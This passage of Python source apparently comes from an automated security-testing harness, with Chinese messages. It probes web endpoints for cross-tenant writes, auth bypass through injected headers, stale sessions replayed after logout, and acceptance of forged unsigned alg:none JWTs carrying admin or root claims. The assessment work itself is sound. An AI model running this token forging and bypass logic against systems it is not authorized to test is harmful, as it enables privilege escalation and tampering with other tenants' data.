            expect_marker = marker if (isinstance(target_val, str) and marker in target_val) else ""
            payload = _write_probe_payload(task, target_field, target_val, json_mode=_write_contract_json_mode(task))
        else:
            payload = {}
        req_desc = json.dumps(payload, ensure_ascii=False, default=str)
        try:
            w_resp, used_enc, audit_body = _send_write_with_contract(lambda _m, _u, **kw: _call_as_actor(req_fn, picked_id, sessions, _m, _u, **kw), task, method, target_url, payload)
        except Exception as exc:                                  # noqa: BLE001
            return _record_skip("write_probe_request_error", f"跨租户写请求异常：{type(exc).__name__}", actor_id=picked_id)
        if w_resp is None:
            return _record_skip("write_probe_no_response", "跨租户写请求未取得响应，跳过后续读回与判定", actor_id=picked_id)
        w_st, w_body, actual_used_raw = getattr(w_resp, "status_code", None), getattr(w_resp, "text", None) or "", getattr(w_resp, "identity_used", None)
        if not isinstance(actual_used_raw, str) or not (actual_used := actual_used_raw.strip()):
            return _record_skip("write_probe_missing_identity_used", "跨租户写重放响应缺少实际执行身份（identity_used），拒绝归因", actor_id=picked_id)
        if actual_used != picked_id:
            return _record_skip("write_probe_identity_mismatch", f"跨租户写重放实际身份（{actual_used}）与预期（{picked_id}）不一致，拒绝归因", actor_id=actual_used)
        try:
            w_ref, w_ln, w_lp = audit_fn(rundir, method=method, url=target_url, request_body=audit_body or req_desc, status=w_st, body=w_body[:600], identity=actual_used, source="write_authz_probe", extra={"phase": "cross_tenant_write", "encoding": used_enc, "owner_reader": reader_id, "payload_fields": sorted(payload.keys())})
        except Exception:                                         # noqa: BLE001
            w_ref, w_ln, w_lp = "", 0, ""
        if not _is_write_accepted_response(w_resp, target_url):
            return _plain_att(w_st, w_body, actual_used, f"跨租户写请求未被接受（HTTP {w_st!r}），未形成持久化写入", req_body=req_desc, ref=w_ref, refs=([w_ref] if w_ref else []), method_used=method, url_used=target_url, source="harness:multi_actor_replay:write_probe", tier=evidence_assert.TIER_EXPLAINED, extra={"write_probe": {"mode": "cross_tenant_write", "actor": actual_used, "method": method, "target_url": target_url, "write_status": w_st, "write_accepted": False}}, log_path=w_lp, audit_line=w_ln)

        best_diff = best_before = best_after = None
        for rb_u, page in pre_pages.items():
            if (aft_page := _read_owner_page(rb_u, "owner_readback_after")) is None:
                continue
            diff = evidence_assert.assess_write_readback_diff(page.get("body") or "", aft_page["body"], marker=expect_marker, before_status=page.get("status"), after_status=aft_page["status"], content_type=aft_page["content_type"] or page.get("content_type") or "")
            if diff.get("changed") and diff.get("kind") not in ("dirty", "unchanged") and (diff.get("marker_added") is True if expect_marker else (diff.get("kind") == "json_diff" and (target_field in (diff.get("changed_keys") or ()) if target_field else bool(diff.get("changed_keys"))))):
                best_diff, best_before, best_after = diff, page, aft_page
                break
        if best_diff is None or best_before is None or best_after is None:
            return _plain_att(w_st, w_body, actual_used, "跨租户写请求返回 2xx，但属主读回前后快照未观测到持久化变更（不判定）", req_body=req_desc, ref=w_ref, refs=[r for r in (w_ref,) if r], method_used=method, url_used=target_url, source="harness:multi_actor_replay:write_probe", tier=evidence_assert.TIER_EXPLAINED, extra={"write_probe": {"mode": "cross_tenant_write", "actor": actual_used, "method": method, "target_url": target_url, "write_status": w_st, "write_accepted": True, "readback_changed": False}}, log_path=w_lp, audit_line=w_ln)

        wp_meta = {"mode": "cross_tenant_write", "actor": actual_used, "owner_reader": best_after.get("identity") or reader_id, "method": method, "target_url": target_url, "write_status": w_st, "write_accepted": True, "write_encoding": used_enc, "readback_url": best_after["url"], "readback_before_status": best_before.get("status"), "readback_after_status": best_after.get("status"), "changed": True, "changed_kind": best_diff.get("kind"), "changed_keys": list(best_diff.get("changed_keys") or []), "owner": actors.get("owner_value") or ""}
        snaps = {"before": best_before.get("body") or "", "after": best_after.get("body") or "", "action_count": 1, "readback_url": best_after["url"], "changed": True, "changed_keys": list(best_diff.get("changed_keys") or [])}
        after_resp_obj = types.SimpleNamespace(status_code=best_after.get("status"), text=best_after.get("body") or "", headers={"Content-Type": best_after.get("content_type") or "application/json"}, identity_used=best_after.get("identity") or reader_id)
        ctx = _build_ctx(
            task, actor_id=actual_used, req_method=method, req_url=target_url, req_body=audit_body or req_desc, resp=after_resp_obj, runtime=runtime,
            baseline={"actor": best_before.get("identity") or reader_id, "url": best_before.get("url"), "method": "GET", "status": best_before.get("status"), "headers": {"content-type": best_before.get("content_type") or ""}, "body": best_before.get("body") or ""},
            contrast={"actor": best_after.get("identity") or reader_id, "url": best_after.get("url"), "method": "GET", "status": best_after.get("status"), "headers": {"content-type": best_after.get("content_type") or ""}, "body": best_after.get("body") or ""},
            extra={"ownership": ownership_index, "write_probe": wp_meta, "snapshots": snaps},
        )
        verdict = _pin_task_resource(evidence_assert.assess_evidence(kind, best_after.get("body") or "", json.dumps({"method": method, "url": target_url, "body": payload}, ensure_ascii=False, default=str), best_after.get("status"), "", context=ctx, proposition={"principal": actual_used, "action": method, "resource": target_url}), endpoint)
        refs = [r for r in dict.fromkeys((w_ref, best_before.get("ref"), best_after.get("ref"))) if isinstance(r, str) and r]
        return _finish_verdict(verdict, actor_id=actual_used, method_used=method, url_used=target_url, req_body=req_desc, body_text=best_after.get("body") or "", status_for_att=best_after.get("status"), refs=refs, ref_log_path=w_lp, ref_audit_line=w_ln, source="harness:multi_actor_replay:write_probe", extra_fields={"write_probe": wp_meta, "snapshots": snaps}, finding_endpoint=endpoint if target_url == endpoint else target_url)

def _jwt_probe_send_kwargs(method: str, endpoint: str) -> tuple[bool, dict]:
    m = str(method or "GET").upper()
    if m in ("GET", "HEAD"):
        return True, {}
    if m == "POST":
        import guard as _guard_jwt
        p = contracts.url_path(endpoint)
        if not tools.is_strict_readonly() and not _guard_jwt.is_logout_url(endpoint) and not _guard_jwt.is_destructive_action_url(endpoint, method="POST") and bool(contracts.JWT_POST_VERIFY_PATH_RE.search(p)):
            return True, {"json": ({"query": "{__typename}"} if re.search(r"(?:^|/)(?:graphql|gql)(?:/|\Z)", p, re.I) else {})}
    return False, {}

def _blackboard_priv_roles(rundir, ep_origin) -> list[str]:
    if not rundir or not ep_origin:
        return []
    try:
        bb = state.get_origin_blackboard(rundir, ep_origin)
        return list(dict.fromkeys(br.strip() for br in ((bb.get("role_enums") or ()) if isinstance(bb, dict) else ()) if isinstance(br, str) and br.strip() and br.strip().lower() not in _LOW_PRIV_ROLE_ENUMS))
    except Exception:                                             # noqa: BLE001
        return []

def _forged_jwt_claim_candidates(rundir, endpoint, auth_ctx) -> list[tuple[str, str]]:
    identity_rows = [i for i in (auth_ctx.get("identities") or ()) if isinstance(i, dict) and i.get("identity_id")]
    cands: list[tuple[str, str]] = []
    for br in _blackboard_priv_roles(rundir, contracts.url_origin(endpoint))[:4]:
        cands.extend((str(ident["identity_id"]).strip(), br) for ident in identity_rows if str(ident.get("identity_id") or "").strip())
        cands.extend((sub, br) for sub in ("admin", "parallax-derived"))
    for ident in identity_rows:
        if iid := str(ident.get("identity_id") or "").strip():
            if role := str((ident.get("claims") if isinstance(ident.get("claims"), dict) else {}).get("role") or "").strip():
                cands.append((iid, role))
            cands.extend((iid, r) for r in ("operator", "admin", "user"))
    cands.extend((sub, r) for sub in ("admin", "parallax-derived") for r in ("operator", "admin", "user", "superadmin", "root"))
    return cands

def _run_jwt_alg_none_replay(task, *, endpoint, method, rundir, runtime, auth_ctx, iso_fn, audit_fn, mk_att, attach_att, attempts_out, own_extra_fn):
    jwt_m_ok, jwt_req_kw = _jwt_probe_send_kwargs(method, endpoint)
    if not jwt_m_ok:
        if attempts_out is not None:
            _append_attempt(gate_skip_attempt(mk_att, task, "jwt_alg_none_method_unsupported", "alg:none 令牌探针只允许 GET/HEAD（或非破坏性验签/GraphQL 查询接口），拒绝向常规写方法重放伪造令牌", source="alg_none_skipped"), attempts_out)
        return None
    try:
        bare = iso_fn(method, endpoint, timeout=10, verify=False, **jwt_req_kw)
    except Exception:                                             # noqa: BLE001
        return None
    if (bare_st := getattr(bare, "status_code", None)) not in (401, 403):
        return None
    bare_ref, _, _ = audit_fn(rundir, method=method, url=endpoint, status=bare_st, body="", identity="anonymous", source="alg_none", redact_body=True, extra={"phase": "bare_control"})
    forged_resp, forged_tok, seen_claims = None, None, set()
    for sub, role in _forged_jwt_claim_candidates(rundir, endpoint, auth_ctx)[:12]:
        claims = {"sub": sub, "role": role, "exp": 9999999999, **({"is_admin": True} if role.lower() in ("admin", "superadmin", "root") else {})}
        if (key := json.dumps(claims, sort_keys=True)) in seen_claims:
            continue
        seen_claims.add(key)
        tok = outputs.forge_jwt(None, claims=claims, alg="none")
        try:
            r = iso_fn(method, endpoint, headers={"Authorization": "Bearer " + tok}, timeout=10, verify=False, **jwt_req_kw)
        except Exception:                                         # noqa: BLE001
            continue
        forged_resp, forged_tok = r, tok
        if isinstance(getattr(r, "status_code", None), int) and 200 <= r.status_code < 300:
            break
    if forged_resp is None:
        return None
    alg_ref, aln, alp = audit_fn(rundir, method=method, url=endpoint, status=forged_resp.status_code, body=(forged_resp.text or "")[:400], identity="forged:alg_none", source="alg_none", redact_body=True, extra={"phase": "forged_probe"})
    ctx = _build_ctx(task, actor_id="forged:alg_none", req_method=method, req_url=endpoint, req_headers={"Authorization": "Bearer " + str(forged_tok or "")}, resp=forged_resp, runtime=runtime, baseline={"actor": "anonymous", "status": bare_st, "headers": _lower_headers(bare.headers), "body": bare.text or ""}, contrast={"actor": "forged:alg_none", "status": forged_resp.status_code, "headers": _lower_headers(forged_resp.headers), "body": forged_resp.text or ""}, extra=own_extra_fn({"jwt_alg_none": {"alg": "none", "forged": bool(forged_tok)}}))
    verdict = _pin_task_resource(evidence_assert.assess_evidence("jwt_alg_none", forged_resp.text or "", json.dumps({"alg": "none", "token": bool(forged_tok)}), forged_resp.status_code, "", context=ctx), endpoint)
    passed, supported, reason = bool(verdict.get("passed")), bool(verdict.get("supported")), str(verdict.get("reason") or "")
    ev_refs = [r for r in (bare_ref, alg_ref) if r]
    att = mk_att(task, method, endpoint, None, forged_resp.status_code, forged_resp.text or "", bool(passed and supported), reason, source="alg_none")
    att.update(_verdict_attempt_fields(verdict))
    attach_att(att, ev_ref=alg_ref or bare_ref, ev_refs=ev_refs, log_path=alp, audit_line=aln)
    if not (passed and supported):
        if attempts_out is not None:
            _append_attempt(att, attempts_out)
        if os.environ.get("FX_JWT_KEYCHAIN", "1").strip() != "0":
            return _run_jwt_keychain_probes(task, endpoint=endpoint, method=method, bare=bare, bare_st=bare_st, bare_ref=bare_ref, claims={"sub": "admin", "role": "admin", "is_admin": True, "exp": 9999999999}, iso_fn=iso_fn, audit_fn=audit_fn, mk_att=mk_att, attach_att=attach_att, runtime=runtime, rundir=rundir, attempts_out=attempts_out, extra_ctx_fn=own_extra_fn)
        return None
    if rundir and forged_tok and (alg_origin := contracts.url_origin(endpoint)):
        try:
            state.record_derived_artifact(rundir, {"kind": "bearer_jwt", "name": "jwt_alg_none.token", "value": str(forged_tok).strip(), "origin": endpoint, "source_task_id": str(task.get("task_id") or ""), "source_ref": alg_ref or bare_ref}, target_origin=alg_origin)
        except (ValueError, OSError):
            pass
    return _commit_confirmed_finding(task, [att], attempts_out, attack="jwt_alg_none", endpoint=endpoint, method=method, title=f"接受 alg:none 无签名 JWT：{endpoint}", model_evidence=(forged_resp.text or ""), request={"method": method, "url": endpoint, "body": None}, response_short=(forged_resp.text or ""), evidence_ref=alg_ref or bare_ref, evidence_refs=ev_refs, source="harness:multi_actor_replay", reason=reason, verdict=verdict)

def _run_stale_session_replay(task, *, endpoint, method, rundir, runtime, req_fn, iso_fn, audit_fn, mk_att, attach_att, attempts_out, own_extra_fn):
    rb_url, iid = _infer_readback_url(task, endpoint), str((runtime.get("task_auth") or {}).get("identity_id") or "anonymous")
    if not rb_url or iid == "anonymous":
        return None
    id_ctx = tools._identity_state()
    act_mat = id_ctx.material.get(id_ctx.active_identity) if isinstance(getattr(id_ctx, "material", None), dict) else None
    has_pin, orig_pin = (isinstance(act_mat, dict) and ("pin_session" in act_mat)), (act_mat.get("pin_session") if isinstance(act_mat, dict) else None)

    @contextlib.contextmanager
    def _pin_mode(pin_val, *, require_active=False):
        should_set = isinstance(act_mat, dict) and (not require_active or id_ctx.active_identity == iid)
        try:
            if should_set:
                act_mat["pin_session"] = pin_val
            yield
        finally:
            if should_set:
                if has_pin:
                    act_mat["pin_session"] = orig_pin
                else:
                    act_mat.pop("pin_session", None)

    anon_st, anon_txt, anon_hdrs, anon_ref = None, "", {}, ""
    if callable(iso_fn):
        try:
            with _pin_mode(False):
                anon_resp = iso_fn("GET", rb_url, timeout=10, allow_redirects=False)
        except Exception:                                         # noqa: BLE001
            anon_resp = None
        if anon_resp is not None:
            anon_st, anon_txt, anon_hdrs = getattr(anon_resp, "status_code", None), getattr(anon_resp, "text", None) or "", _lower_headers(getattr(anon_resp, "headers", None))
            anon_ref, _, _ = audit_fn(rundir, method="GET", url=rb_url, status=anon_st, body=anon_txt[:400], identity="anonymous", source="stale_session", extra={"phase": "anon_control"})
    try:
        with _pin_mode(True, require_active=True):
            pre, rev, post = req_fn("GET", rb_url, timeout=10, allow_redirects=False), req_fn(method, endpoint, timeout=10, allow_redirects=False), req_fn("GET", rb_url, timeout=10, allow_redirects=False)
    except Exception:                                             # noqa: BLE001
        return None
    pre_ref, _, _ = audit_fn(rundir, method="GET", url=rb_url, status=pre.status_code, body=(pre.text or "")[:400], identity=iid, source="stale_session", extra={"phase": "pre_revoke"})
    rev_ref, _, _ = audit_fn(rundir, method=method, url=endpoint, status=rev.status_code, body=(rev.text or "")[:400], identity=iid, source="stale_session", extra={"phase": "revoke"})
    post_ref, post_ln, post_lp = audit_fn(rundir, method="GET", url=rb_url, status=post.status_code, body=(post.text or "")[:400], identity=iid, source="stale_session", extra={"phase": "post_revoke_replay"})
    ctx = _build_ctx(task, actor_id=iid, req_method="GET", req_url=rb_url, resp=post, runtime=runtime, baseline={"actor": iid, "status": pre.status_code, "headers": _lower_headers(pre.headers), "body": pre.text or ""}, contrast={"actor": iid, "status": post.status_code, "headers": _lower_headers(post.headers), "body": post.text or ""}, extra=own_extra_fn({"revoke_status": rev.status_code, "anon_status": anon_st, "anon_body": anon_txt, "anon_headers": anon_hdrs}))
    verdict = _pin_task_resource(evidence_assert.assess_evidence("stale_session", post.text or "", json.dumps({"revoke_status": rev.status_code, "anon_status": anon_st, "anon_body": anon_txt}, ensure_ascii=False), post.status_code, "", context=ctx), endpoint)
    passed, supported, reason = bool(verdict.get("passed")), bool(verdict.get("supported")), str(verdict.get("reason") or "")
    ev_refs = [r for r in (anon_ref, pre_ref, rev_ref, post_ref) if r]
    att = mk_att(task, "GET", rb_url, None, post.status_code, post.text or "", bool(passed and supported), reason, source="stale_session")
    att["identity_used"] = iid
    att.update(_verdict_attempt_fields(verdict))
    attach_att(att, ev_ref=post_ref or rev_ref, ev_refs=ev_refs, log_path=post_lp, audit_line=post_ln)
    if not (passed and supported):
        fnd_t2 = _t2_finding_for(task, verdict, attack="stale_session", endpoint=endpoint, method=method, reason=reason, evidence_ref=post_ref or rev_ref, evidence_refs=ev_refs, body=post.text or "", source="harness:multi_actor_replay:stale_session")
        if fnd_t2 is not None:
            _project_assert_fields(att, fnd_t2)
        if attempts_out is not None:
            _append_attempt(att, attempts_out)
        return fnd_t2
    return _commit_confirmed_finding(task, [att], attempts_out, attack="stale_session", endpoint=endpoint, method=method, title=f"撤销/注销后旧会话令牌仍可访问受保护接口：{rb_url}", model_evidence=(post.text or ""), request={"method": "GET", "url": rb_url, "body": None}, response_short=(post.text or ""), evidence_ref=post_ref or rev_ref, evidence_refs=ev_refs, source="harness:multi_actor_replay", reason=reason, verdict=verdict)

def run_multi_actor_replay(task, attempts, runtime, *, attempts_out=None):
    attack, kind = str(task.get("attack") or "").strip().lower(), _resolve_replay_kind(task.get("attack"))
    endpoint, method = str(task.get("endpoint") or ""), str(task.get("method") or "GET").upper()
    rundir, auth_ctx = runtime.get("rundir"), runtime.get("auth_context") or {}
    req_fn, iso_fn, audit_fn = runtime["request_fn"], runtime["isolated_request_fn"], runtime["audit_fn"]
    mk_att, attach_att = runtime["harness_attempt_fn"], runtime["attach_audit_fn"]
    if not endpoint:
        return None
    if contracts.has_placeholders(endpoint) and rundir:
        try:
            try:
                from . import resource_graph as _rg_mod
            except ImportError:
                import resource_graph as _rg_mod
            if (rg_bound := _rg_mod.resolve_consumer_binding(_rg_mod.load_resource_graph(rundir), task)) and rg_bound.get("object_id"):
                if (new_ep := _rg_mod.bind_url_placeholder(endpoint, str(rg_bound["object_id"]))) and not contracts.has_placeholders(new_ep):
                    endpoint = new_ep
                    task = dict(task, endpoint=new_ep, bound_object_id=str(rg_bound["object_id"]), **({"bound_owner_identity": str(rg_bound["owner_identity"])} if rg_bound.get("owner_identity") else {}))
        except Exception:                                         # noqa: BLE001
            pass
    if method in contracts.WRITE_METHODS and attack in ("idor", "func_authz", "unauth_access"):
        if write_authz_replay_enabled():
            return _run_write_authz_replay(task, attempts, runtime, attempts_out=attempts_out)
        if attack == "unauth_access" and method in ("PUT", "PATCH", "DELETE") and not resolve_state_probe_allowed(runtime.get("allow_state_probe")) and isinstance(task, dict):
            task, method = dict(task, method="GET", discovered_method=method), "GET"
        else:
            return None
    l0_ownership_index = _ownership_index_for_runtime(runtime)
    own_extra = lambda extra=None: {"ownership": l0_ownership_index, **(dict(extra) if isinstance(extra, dict) else {})}
    if attack == "jwt_alg_none":
        return _run_jwt_alg_none_replay(task, endpoint=endpoint, method=method, rundir=rundir, runtime=runtime, auth_ctx=auth_ctx, iso_fn=iso_fn, audit_fn=audit_fn, mk_att=mk_att, attach_att=attach_att, attempts_out=attempts_out, own_extra_fn=own_extra)
    if attack == "stale_session":
        return _run_stale_session_replay(task, endpoint=endpoint, method=method, rundir=rundir, runtime=runtime, req_fn=req_fn, iso_fn=iso_fn, audit_fn=audit_fn, mk_att=mk_att, attach_att=attach_att, attempts_out=attempts_out, own_extra_fn=own_extra)
    if attack not in ("idor", "unauth_access", "func_authz", "auth_bypass") or method != "GET":
        return None

    def _build_att(status_code, body_text, ok_flag, why_text, *, actor_id, req_url=None):
        eff_url = str(req_url or endpoint)
        try:
            att_obj = mk_att(task, "GET", eff_url, None, status_code, body_text, ok_flag, why_text, source="multi_actor_replay", identity_used=actor_id)
        except TypeError:
            att_obj = mk_att(task, "GET", eff_url, None, status_code, body_text, ok_flag, why_text, source="multi_actor_replay")
        if isinstance(att_obj, dict):
            att_obj["identity_used"] = actor_id
        return att_obj

    def _fail(why_text, *, actor_id="anonymous", error_code="replay_error", status_code=None, body_text="", ev_ref="", ev_refs=None, log_path="", audit_line=0):
        att_fail = _build_att(status_code, body_text, False, why_text, actor_id=actor_id)
        if isinstance(att_fail, dict):
            att_fail.update(assert_error=str(error_code or "replay_error"), assert_tier=None, assert_terminal=False, assert_passed=False, assert_supported=False, assert_state="not_evaluated", assert_reason=why_text)
            clean_refs = [r for r in (ev_refs or ([ev_ref] if ev_ref else [])) if isinstance(r, str) and r.strip()]
            clean_ref = ev_ref.strip() if isinstance(ev_ref, str) and ev_ref.strip() else (clean_refs[0] if clean_refs else "")
            if clean_ref or clean_refs:
                attach_att(att_fail, ev_ref=clean_ref, ev_refs=clean_refs, log_path=log_path, audit_line=audit_line)
            else:
                att_fail.update(evidence_ref="", evidence_refs=[], log_path="", audit_line=0)
            _append_attempt(att_fail, attempts_out)
        return None

    try:
        bare = iso_fn("GET", endpoint, timeout=10, verify=False)
    except Exception as exc:                                      # noqa: BLE001
        return _fail(f"匿名基线请求失败：{type(exc).__name__}", error_code="bare_request_error")
    try:
        bare_ref, bln, blp = audit_fn(rundir, method="GET", url=endpoint, status=bare.status_code, body=bare.text or "", identity="anonymous", source="multi_actor_replay", extra={"phase": "anonymous_baseline"})
    except Exception as exc:                                      # noqa: BLE001
        return _fail(f"匿名基线审计落盘失败：{type(exc).__name__}", error_code="bare_audit_error", status_code=getattr(bare, "status_code", None), body_text=(getattr(bare, "text", None) or ""))
    if not isinstance(bare_ref, str) or not bare_ref.strip():
        return _fail("匿名基线审计未返回有效证据指针，已拒绝评估", error_code="bare_audit_ref_missing", status_code=getattr(bare, "status_code", None), body_text=(getattr(bare, "text", None) or ""))

    if attack == "auth_bypass" and getattr(bare, "status_code", None) in (401, 403):
        bare_body_norm = (getattr(bare, "text", None) or "").strip()
        for hname, hval in _single_bypass_header_variants(endpoint):
            one_hdrs = {hname: hval}
            try:
                bhr = iso_fn("GET", endpoint, headers=one_hdrs, timeout=10, verify=False)
            except Exception:                                     # noqa: BLE001
                continue
            bh_st, bh_text = (getattr(bhr, "status_code", None), getattr(bhr, "text", None) or "") if bhr is not None else (None, "")
            if not (isinstance(bh_st, int) and 200 <= bh_st < 300 and bh_text.strip() and bh_text.strip() != bare_body_norm):
                continue
            try:
                bh_usable, _ = evidence_assert.auth_content_usable(bh_text, _lower_headers(getattr(bhr, "headers", None)).get("content-type", ""))
            except Exception:                                     # noqa: BLE001
                bh_usable = False
            if not bh_usable:
                continue
            try:
                bh_ref, bh_ln, bh_lp = audit_fn(rundir, method="GET", url=endpoint, status=bh_st, body=auth.redact(bh_text), identity="anonymous", source="multi_actor_replay", extra={"phase": "bypass_header_single_control", "header": hname})
            except Exception:                                     # noqa: BLE001
                continue
            if not isinstance(bh_ref, str) or not bh_ref.strip():
                continue
            bh_ctx = _build_ctx(task, actor_id="anonymous", req_method="GET", req_url=endpoint, req_headers=one_hdrs, resp=bhr, runtime=runtime, baseline={"actor": "anonymous", "url": endpoint, "method": "GET", "status": bare.status_code, "request_headers": {}, "headers": _lower_headers(getattr(bare, "headers", None)), "body": bare.text or "", "evidence_ref": bare_ref}, contrast={"actor": "anonymous", "url": endpoint, "method": "GET", "status": bh_st, "headers": _lower_headers(getattr(bhr, "headers", None)), "body": bh_text}, extra=own_extra({"bypass_header_control": {"header": hname, "single_variable": True}}))
            bh_verdict = _pin_task_resource(evidence_assert.assess_evidence("auth_bypass", bh_text, json.dumps({"method": "GET", "url": endpoint, "headers": one_hdrs}, ensure_ascii=False), bh_st, "", context=bh_ctx), endpoint)
            if bh_verdict.get("tier") not in (evidence_assert.TIER_T2, evidence_assert.TIER_T3):
                continue
            bh_reason, ev_refs_bh = str(bh_verdict.get("reason") or ""), [bare_ref, bh_ref.strip()]
            bh_att = _build_att(bh_st, bh_text, False, bh_reason, actor_id="anonymous")
            bh_att.update(_verdict_attempt_fields(bh_verdict))
            if isinstance(bh_att.get("request"), dict):
                bh_att["request"]["headers"] = dict(one_hdrs)
            attach_att(bh_att, ev_ref=bh_ref.strip(), ev_refs=ev_refs_bh, log_path=bh_lp, audit_line=bh_ln)
            if bool(bh_verdict.get("passed")) and bool(bh_verdict.get("supported")):
                return _commit_confirmed_finding(task, [bh_att], attempts_out, attack="auth_bypass", endpoint=endpoint, method="GET", title=f"auth_bypass：{endpoint} 单绕过头 {hname} 绕过访问控制", model_evidence=bh_text, request={"method": "GET", "url": endpoint, "headers": dict(one_hdrs), "body": None}, response_short=bh_text, evidence_ref=bh_ref.strip(), evidence_refs=ev_refs_bh, source="harness:multi_actor_replay:bypass_header_control", reason=bh_reason, verdict=bh_verdict)
            t2_bh = _t2_finding_for(task, bh_verdict, attack="auth_bypass", endpoint=endpoint, method="GET", reason=bh_reason, evidence_ref=bh_ref.strip(), evidence_refs=ev_refs_bh, body=bh_text, source="harness:multi_actor_replay:bypass_header_control")
            if t2_bh is not None:
                _project_assert_fields(bh_att, t2_bh)
            _append_attempt(bh_att, attempts_out)
            return t2_bh

    ep_origin = contracts.url_origin(endpoint)
    task_auth = runtime.get("task_auth") if isinstance(runtime.get("task_auth"), dict) else {}
    raw_fixed = task.get("identity_id")
    has_fixed = (isinstance(raw_fixed, str) and bool(raw_fixed.strip())) or bool(task.get("pin_session"))

    if attack in ("unauth_access", "auth_bypass") and getattr(bare, "status_code", None) in (401, 403) and not (has_fixed or task.get("anonymous") or task_auth.get("pin_session") or task_auth.get("auth_conflict")) and ep_origin and isinstance(auth_ctx, dict) and isinstance(auth_ctx.get("identities"), list) and os.environ.get("FX_DERIVED_FORGED_REPLAY", "1").strip() != "0":
        checkpoint = state.read(rundir, "checkpoint") if rundir else None
        records = checkpoint.get("derived_verified_artifacts") if isinstance(checkpoint, dict) else None
        issued_ids = {row["identity_id"] for row in (records.values() if isinstance(records, dict) else ()) if isinstance(row, dict) and isinstance(row.get("identity_id"), str) and row["identity_id"] and row.get("kind") in ("jwt_secret", "jwt_alg_none") and contracts.url_origin(row.get("probe_url")) == ep_origin}
        best_forged_jwt, best_forged_alg, best_forged_score = None, "", 0
        for item in auth_ctx.get("identities") or ():
            if not (isinstance(item, dict) and item.get("source") == "derived-artifact" and isinstance(item.get("identity_id"), str) and item["identity_id"] in issued_ids and isinstance(item.get("origin"), str) and contracts.url_origin(item["origin"]) == ep_origin):
                continue
            sess_obj = item.get("session") if isinstance(item.get("session"), dict) else {}
            if sess_obj.get("origin") and contracts.url_origin(str(sess_obj.get("origin"))) != ep_origin:
                continue
            try:
                hdrs_m, _ = auth.materialise(sess_obj)
            except (AttributeError, KeyError, TypeError):
                return _fail("派生身份会话格式无效", error_code="invalid_derived_session", ev_ref=bare_ref, log_path=blp, audit_line=bln)
            auth_val = next((str(v).strip() for k, v in (hdrs_m or {}).items() if str(k).lower() == "authorization" and isinstance(v, str)), "") or (("Bearer " + item["bearer"].strip()) if isinstance(item.get("bearer"), str) and item["bearer"].strip() else "")
            if not auth_val.lower().startswith("bearer ") or len(parts_jwt := auth_val.split(None, 1)[1].strip().split(".")) != 3:
                continue
            j_hdr, j_pl = evidence_assert._b64url_json(parts_jwt[0]), evidence_assert._b64url_json(parts_jwt[1])
            if isinstance(j_hdr, dict) and isinstance(j_pl, dict):
                j_alg = str(j_hdr.get("alg") or "").strip().lower()
                is_adm = str(j_pl.get("role") or "").strip().lower() in ("admin", "superadmin", "root") or j_pl.get("is_admin") is True
                if (j_alg == "none" or is_adm) and (cand_score := (3 if (is_adm and j_alg != "none") else (2 if is_adm else 1))) > best_forged_score:
                    best_forged_score, best_forged_jwt, best_forged_alg = cand_score, ".".join(parts_jwt), j_alg
        allow_forged, low_priv_ref = bool(best_forged_jwt), ""
        if allow_forged and best_forged_alg != "none" and os.environ.get("FX_DERIVED_LOW_PRIV_GATE", "1").strip() != "0":
            import slot_asserts as _sa_lp
            low_priv_cands: list[tuple[str, dict[str, str]]] = []
            for lp_id, _, lp_hdrs_raw, lp_cookies_raw in _iter_materialised_origin_identities(auth_ctx, ep_origin, include_derived=False):
                lp_actor = _actor_dict(lp_id, runtime, origin=ep_origin)
                lp_role = str(lp_actor.get("role") or "").strip().lower()
                if lp_actor.get("conflicts") or lp_role in _sa_lp._ADMIN_ROLES:
                    continue
                lp_hdrs = {str(k): str(v) for k, v in lp_hdrs_raw.items() if isinstance(v, str) and v}
                if not lp_role and ((jr := _jwt_role_from_headers(lp_hdrs))[0] in _sa_lp._ADMIN_ROLES or jr[1]):
                    continue
                if not any(k.lower() == "cookie" for k in lp_hdrs) and lp_cookies_raw:
                    if c_pairs := [f"{c['name']}={c['value']}" for c in lp_cookies_raw if isinstance(c, dict) and c.get("name") and isinstance(c.get("value"), str) and c["value"] and c["value"] != "<redacted>" and _cookie_applies_to_url(c, endpoint)]:
                        lp_hdrs["Cookie"] = "; ".join(c_pairs)
                if lp_hdrs:
                    low_priv_cands.append((lp_id, lp_hdrs))
            if low_priv_cands:
                lp_id, lp_hdrs = low_priv_cands[0]
                try:
                    lp_resp = iso_fn("GET", endpoint, headers=lp_hdrs, timeout=10, verify=False)
                except Exception:                                 # noqa: BLE001
                    lp_resp = None
                if lp_resp is None:
                    allow_forged = False
                else:
                    lp_st, lp_text = getattr(lp_resp, "status_code", None), (lp_resp.text if isinstance(getattr(lp_resp, "text", None), str) else "")
                    try:
                        lp_ref_raw, _, _ = audit_fn(rundir, method="GET", url=endpoint, status=lp_st, body=auth.redact(lp_text), identity=lp_id, source="multi_actor_replay", extra={"phase": "derived_low_priv_check"})
                        low_priv_ref = lp_ref_raw.strip() if isinstance(lp_ref_raw, str) else ""
                    except Exception:                             # noqa: BLE001
                        allow_forged = False
                    if lp_st not in (401, 403):
                        allow_forged = False
        if best_forged_jwt and allow_forged:
            raw_forged_hdrs = {"Authorization": "Bearer " + best_forged_jwt}
            try:
                forged_resp = iso_fn("GET", endpoint, headers=raw_forged_hdrs, timeout=10, verify=False)
            except Exception as exc:                              # noqa: BLE001
                return _fail(f"派生身份请求失败：{type(exc).__name__}", error_code="derived_request_error", ev_ref=bare_ref, log_path=blp, audit_line=bln)
            if forged_resp is not None:
                f_st, f_text = getattr(forged_resp, "status_code", None), (forged_resp.text if isinstance(getattr(forged_resp, "text", None), str) else "")
                safe_text = auth.redact(f_text.replace(best_forged_jwt, "<redacted>"))
                try:
                    f_ref, fln, flp = audit_fn(rundir, method="GET", url=endpoint, status=f_st, body=safe_text, identity="anonymous", source="multi_actor_replay", extra={"phase": "derived_forged_replay"})
                except Exception as exc:                          # noqa: BLE001
                    return _fail(f"派生身份响应审计失败：{type(exc).__name__}", error_code="derived_audit_error", ev_ref=bare_ref, log_path=blp, audit_line=bln)
                if not isinstance(f_ref, str) or not f_ref.strip():
                    return _fail("派生身份响应缺少审计指针", error_code="derived_audit_ref_missing", ev_ref=bare_ref, log_path=blp, audit_line=bln)
                try:
                    f_usable, _ = evidence_assert.auth_content_usable(f_text, _lower_headers(getattr(forged_resp, "headers", None)).get("content-type", ""))
                except Exception:                                 # noqa: BLE001
                    f_usable = False
                if isinstance(f_st, int) and not isinstance(f_st, bool) and 200 <= f_st < 300 and f_usable and (not f_text.strip() or f_text.strip() != (bare.text or "").strip()):
